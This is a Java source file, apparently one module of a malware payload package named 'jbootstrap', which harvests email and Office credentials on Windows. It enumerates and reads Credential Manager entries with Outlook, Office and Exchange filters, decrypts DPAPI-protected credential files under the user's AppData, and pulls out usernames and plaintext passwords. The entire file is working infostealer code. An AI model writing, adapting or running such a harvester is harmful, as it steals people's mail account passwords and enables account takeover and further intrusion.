package dev.jbootstrap.payload.browser;

import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;

import com.sun.jna.platform.win32.Crypt32Util;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Windows Credential Manager harvest for mail / Office targets
 * (Exchange / Outlook / Office365 store secrets here, not in SMTP registry keys).
 */
final class WindowsCredentialHarvest {

    private static final String LOG = "cred-harvest";
    private static final int CRED_ENUMERATE_ALL_CREDENTIALS = 0x1;
    private static final Pattern EMAIL = Pattern.compile(
            "[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}");

    private WindowsCredentialHarvest() {}

    record Entry(
            String target,
            String username,
            String password,
            int type,
            String source,
            String blobBase64) {}

    interface Advapi32Cred extends StdCallLibrary {
        Advapi32Cred INSTANCE = Native.load("advapi32", Advapi32Cred.class, W32APIOptions.UNICODE_OPTIONS);

        boolean CredEnumerateW(String filter, int flags, IntByReference count, PointerByReference creds);

        boolean CredReadW(String targetName, int type, int flags, PointerByReference pCredential);

        void CredFree(Pointer cred);
    }

    /** All credentials whose target looks mail/office related. */
    static List<Entry> collectMailRelated() {
        return collectMailRelated(List.of());
    }

    /**
     * Mail-related CredMan entries + targeted CredRead for known emails
     * + DPAPI credential files under Microsoft\\Credentials.
     */
    static List<Entry> collectMailRelated(List<String> knownEmails) {
        List<Entry> all = enumerateAll();
        List<Entry> out = new ArrayList<>();
        Set<String> seen = new LinkedHashSet<>();
        for (Entry e : all) {
            if (e == null || !looksMailRelated(e.target(), e.username())) {
                continue;
            }
            String key = (e.target() + "|" + e.username()).toLowerCase(Locale.ROOT);
            if (seen.add(key)) {
                out.add(e);
            }
        }
        for (Entry e : readKnownTargets(knownEmails)) {
            String key = (e.target() + "|" + e.username()).toLowerCase(Locale.ROOT);
            if (seen.add(key)) {
                out.add(e);
            }
        }
        for (Entry e : decryptCredentialFilesMail()) {
            String key = (e.target() + "|" + e.username() + "|" + e.password()).toLowerCase(Locale.ROOT);
            if (seen.add(key)) {
                out.add(e);
            }
        }
        DevLog.info(LOG, "mail-related credentials=" + out.size() + " (of " + all.size() + " enumerated)");
        return out;
    }

    static List<Entry> enumerateAll() {
        List<Entry> out = new ArrayList<>();
        Set<String> seen = new LinkedHashSet<>();
        int[] flagSets = {0, CRED_ENUMERATE_ALL_CREDENTIALS};
        String[] filters = {
            null,
            "MicrosoftOffice*",
            "Outlook*",
            "outlook*",
            "SSO_POP_Device*",
            "Microsoft_*",
            "LegacyGeneric:target=*",
            "WindowsLive*",
            "mso_*"
        };
        for (int flags : flagSets) {
            for (String filter : filters) {
                IntByReference count = new IntByReference();
                PointerByReference pref = new PointerByReference();
                if (!Advapi32Cred.INSTANCE.CredEnumerateW(filter, flags, count, pref)
                        || count.getValue() <= 0
                        || pref.getValue() == null) {
                    continue;
                }
                try {
                    Pointer arr = pref.getValue();
                    for (int i = 0; i < count.getValue(); i++) {
                        Pointer pCred = arr.getPointer((long) i * Native.POINTER_SIZE);
                        Entry e = parseCred(pCred, "CredEnumerate");
                        if (e == null) {
                            continue;
                        }
                        String key = (e.target() + "|" + e.username()).toLowerCase(Locale.ROOT);
                        if (seen.add(key)) {
                            out.add(e);
                        }
                    }
                } finally {
                    Advapi32Cred.INSTANCE.CredFree(pref.getValue());
                }
            }
        }
        return out;
    }

    private static List<Entry> readKnownTargets(List<String> emails) {
        List<Entry> out = new ArrayList<>();
        if (emails == null || emails.isEmpty()) {
            return out;
        }
        Set<String> targets = new LinkedHashSet<>();
        for (String email : emails) {
            if (email == null || email.isBlank() || !email.contains("@")) {
                continue;
            }
            String e = email.trim();
            targets.add(e);
            targets.add("Outlook");
            targets.add("outlook");
            targets.add("MicrosoftOffice16_Data:SSPI:" + e);
            targets.add("MicrosoftOffice15_Data:SSPI:" + e);
            targets.add("MicrosoftOffice14_Data:SSPI:" + e);
            targets.add("MicrosoftOffice16_Data:" + e);
            targets.add("SSO_POP_Device");
            targets.add("LegacyGeneric:target=Outlook:" + e);
            targets.add("LegacyGeneric:target=MicrosoftOffice16_Data:SSPI:" + e);
            targets.add("WindowsLive:target=virtualapp/didlogical");
            targets.add("mso_" + e);
        }
        int[] types = {1, 2, 3, 4}; // GENERIC, DOMAIN_PASSWORD, DOMAIN_CERTIFICATE, DOMAIN_VISIBLE_PASSWORD
        for (String target : targets) {
            for (int type : types) {
                PointerByReference pref = new PointerByReference();
                if (!Advapi32Cred.INSTANCE.CredReadW(target, type, 0, pref) || pref.getValue() == null) {
                    continue;
                }
                try {
                    Entry e = parseCred(pref.getValue(), "CredRead");
                    if (e != null) {
                        out.add(e);
                    }
                } finally {
                    Advapi32Cred.INSTANCE.CredFree(pref.getValue());
                }
            }
        }
        return out;
    }

    private static List<Entry> decryptCredentialFilesMail() {
        List<Entry> out = new ArrayList<>();
        List<Path> dirs = new ArrayList<>();
        String local = System.getenv("LOCALAPPDATA");
        String roaming = System.getenv("APPDATA");
        if (local != null && !local.isBlank()) {
            dirs.add(Path.of(local, "Microsoft", "Credentials"));
        }
        if (roaming != null && !roaming.isBlank()) {
            dirs.add(Path.of(roaming, "Microsoft", "Credentials"));
        }
        for (Path dir : dirs) {
            if (!Files.isDirectory(dir)) {
                continue;
            }
            try (DirectoryStream<Path> ds = Files.newDirectoryStream(dir)) {
                for (Path file : ds) {
                    if (!Files.isRegularFile(file)) {
                        continue;
                    }
                    try {
                        byte[] enc = Files.readAllBytes(file);
                        if (enc.length < 32 || enc.length > 2 * 1024 * 1024) {
                            continue;
                        }
                        byte[] dec;
                        try {
                            dec = Crypt32Util.cryptUnprotectData(enc);
                        } catch (Exception e) {
                            continue;
                        }
                        if (dec == null || dec.length < 8) {
                            continue;
                        }
                        String probe16 = new String(dec, StandardCharsets.UTF_16LE);
                        String probe8 = new String(dec, StandardCharsets.ISO_8859_1);
                        String probe = (probe16 + "\n" + probe8).toLowerCase(Locale.ROOT);
                        if (!looksMailRelated(probe, "") && !probe.contains("@")) {
                            continue;
                        }
                        // Skip pure RDP
                        if (probe.contains("termsrv/") && !probe.contains("outlook") && !probe.contains("office")) {
                            continue;
                        }
                        Entry parsed = parseMailCredFile(dec, file.getFileName().toString());
                        if (parsed != null) {
                            out.add(parsed);
                        }
                    } catch (Exception e) {
                        DevLog.warn(LOG, "credfile: " + e.getMessage());
                    }
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "cred dir: " + e.getMessage());
            }
        }
        return out;
    }

    private static Entry parseMailCredFile(byte[] dec, String fileName) {
        List<String> strings = extractUtf16Strings(dec, 4);
        String target = "";
        String user = "";
        for (String s : strings) {
            if (s == null || s.isBlank()) {
                continue;
            }
            String sl = s.toLowerCase(Locale.ROOT);
            if (target.isBlank() && (looksMailRelated(s, "") || s.contains("@"))) {
                target = s;
            }
            if (user.isBlank() && s.contains("@") && s.length() < 256) {
                user = s;
            }
            if (user.isBlank() && (sl.contains("\\") || EMAIL.matcher(s).find()) && s.length() < 256) {
                Matcher m = EMAIL.matcher(s);
                if (m.find()) {
                    user = m.group();
                } else if (sl.contains("\\")) {
                    user = s;
                }
            }
        }
        if (target.isBlank()) {
            target = "CredentialFile:" + fileName;
        }
        // Password often last printable short string that is not email/target
        String pass = "";
        for (int i = strings.size() - 1; i >= 0; i--) {
            String s = strings.get(i);
            if (s == null || s.isBlank() || s.length() > 256) {
                continue;
            }
            if (s.equalsIgnoreCase(target) || s.equalsIgnoreCase(user)) {
                continue;
            }
            if (s.contains("@") && s.equals(user)) {
                continue;
            }
            String sl = s.toLowerCase(Locale.ROOT);
            if (sl.startsWith("termsrv/") || sl.contains("microsoft\\") || sl.contains("://")) {
                continue;
            }
            if (isPrintable(s) && s.length() >= 1) {
                pass = s;
                break;
            }
        }
        String b64 = Base64.getEncoder().encodeToString(dec);
        if (pass.isBlank() && user.isBlank() && !target.toLowerCase(Locale.ROOT).contains("outlook")
                && !target.toLowerCase(Locale.ROOT).contains("office")
                && !target.contains("@")) {
            return null;
        }
        return new Entry(
                target,
                user,
                pass,
                0,
                "Credential File (" + fileName + ")",
                pass.isBlank() ? b64 : "");
    }

    private static List<String> extractUtf16Strings(byte[] data, int minChars) {
        List<String> out = new ArrayList<>();
        int i = 0;
        while (i + 2 < data.length) {
            if (data[i] == 0 && data[i + 1] == 0) {
                i += 2;
                continue;
            }
            // Heuristic: ASCII char in UTF-16LE
            if (data[i + 1] == 0 && data[i] >= 0x20 && data[i] < 0x7f) {
                int start = i;
                StringBuilder sb = new StringBuilder();
                while (i + 1 < data.length && data[i + 1] == 0 && data[i] != 0) {
                    char c = (char) (data[i] & 0xff);
                    if (c < 0x20 && c != '\t' && c != '\n' && c != '\r') {
                        break;
                    }
                    sb.append(c);
                    i += 2;
                }
                if (sb.length() >= minChars) {
                    out.add(sb.toString());
                }
                continue;
            }
            i++;
        }
        return out;
    }

    private static boolean looksMailRelated(String target, String user) {
        String t = (target == null ? "" : target).toLowerCase(Locale.ROOT);
        String u = (user == null ? "" : user).toLowerCase(Locale.ROOT);
        if (t.contains("termsrv") && !t.contains("outlook") && !t.contains("office") && !t.contains("@")) {
            return false;
        }
        return t.contains("outlook")
                || t.contains("office")
                || t.contains("exchange")
                || t.contains("microsoftonline")
                || t.contains("office365")
                || t.contains("smtp")
                || t.contains("imap")
                || t.contains("pop3")
                || t.contains("mail")
                || t.contains("sspi")
                || t.contains("sso_pop")
                || t.contains("msoauth")
                || t.contains("windowslive")
                || t.contains("eas")
                || t.contains("activesync")
                || u.contains("@");
    }

    private static Entry parseCred(Pointer p, String via) {
        if (p == null) {
            return null;
        }
        try {
            boolean x64 = Native.POINTER_SIZE == 8;
            int type = p.getInt(4);
            Pointer targetPtr = p.getPointer(8);
            String target = readWide(targetPtr);
            if (target == null || target.isBlank()) {
                return null;
            }
            int blobSize = x64 ? p.getInt(32) : p.getInt(24);
            Pointer blobPtr = x64 ? p.getPointer(40) : p.getPointer(28);
            Pointer userPtr = x64 ? p.getPointer(72) : p.getPointer(48);
            String user = readWide(userPtr);
            String pass = "";
            String b64 = "";
            if (blobPtr != null && blobSize > 0 && blobSize < 512 * 1024) {
                byte[] blob = blobPtr.getByteArray(0, blobSize);
                pass = decodeBlob(blob);
                if (pass.isBlank()) {
                    b64 = Base64.getEncoder().encodeToString(blob);
                }
            }
            return new Entry(
                    target,
                    user == null ? "" : user,
                    pass,
                    type,
                    "Credential Manager (" + via + ")",
                    b64);
        } catch (Exception e) {
            DevLog.warn(LOG, "parseCred: " + e.getMessage());
            return null;
        }
    }

    private static String decodeBlob(byte[] blob) {
        if (blob == null || blob.length == 0) {
            return "";
        }
        String utf16 = new String(blob, StandardCharsets.UTF_16LE).replace("\u0000", "").trim();
        if (isPrintable(utf16)) {
            return utf16;
        }
        String utf8 = new String(blob, StandardCharsets.UTF_8).replace("\u0000", "").trim();
        if (isPrintable(utf8)) {
            return utf8;
        }
        return "";
    }

    private static boolean isPrintable(String s) {
        if (s == null || s.isBlank() || s.length() > 2048) {
            return false;
        }
        int bad = 0;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c < 0x20 && c != '\t' && c != '\n' && c != '\r') {
                bad++;
            }
        }
        return bad * 4 < s.length();
    }

    private static String readWide(Pointer p) {
        if (p == null) {
            return null;
        }
        try {
            return p.getWideString(0);
        } catch (Exception e) {
            return null;
        }
    }
}
